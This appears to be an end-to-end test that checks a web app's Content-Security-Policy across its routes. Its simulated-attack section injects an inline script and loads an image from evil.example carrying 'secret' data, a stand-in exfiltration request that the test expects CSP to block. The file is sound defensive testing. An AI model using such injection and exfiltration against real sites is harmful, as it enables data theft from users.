import { expect, test } from './helpers/test'

test('the Content-Security-Policy allows the app and nothing else', async ({
  page,
  cspViolations,
}) => {
  // The second visit runs under the service worker, which loads things on its own
  for (const path of [
    '/',
    '/',
    '/wager',
    '/elicit',
    '/learn',
    '/login',
    '/account',
    '/admin',
    '/new',
    '/wagers',
    '/stats',
    '/reminders',
    '/invitations',
    '/results',
    '/join',
    '/privacy',
    '/contact',
  ]) {
    await page.goto(path)
    await expect(page.getByRole('heading', { level: 1 })).toBeVisible()
    await page.evaluate(() => navigator.serviceWorker?.ready.then(() => null))
  }
  expect(cspViolations).toEqual([])

  // What an attacker would try
  await page.evaluate(() => {
    const script = document.createElement('script')
    script.textContent = 'window.hacked = true'
    document.body.append(script)
    const image = new Image()
    image.src = 'https://evil.example/?data=secret'
  })
  await expect.poll(() => cspViolations.length).toBeGreaterThanOrEqual(2)
  expect(cspViolations.join()).toContain('script-src')
  expect(cspViolations.join()).toContain('img-src')
  expect(await page.evaluate(() => 'hacked' in window)).toBe(false)
  cspViolations.length = 0
})
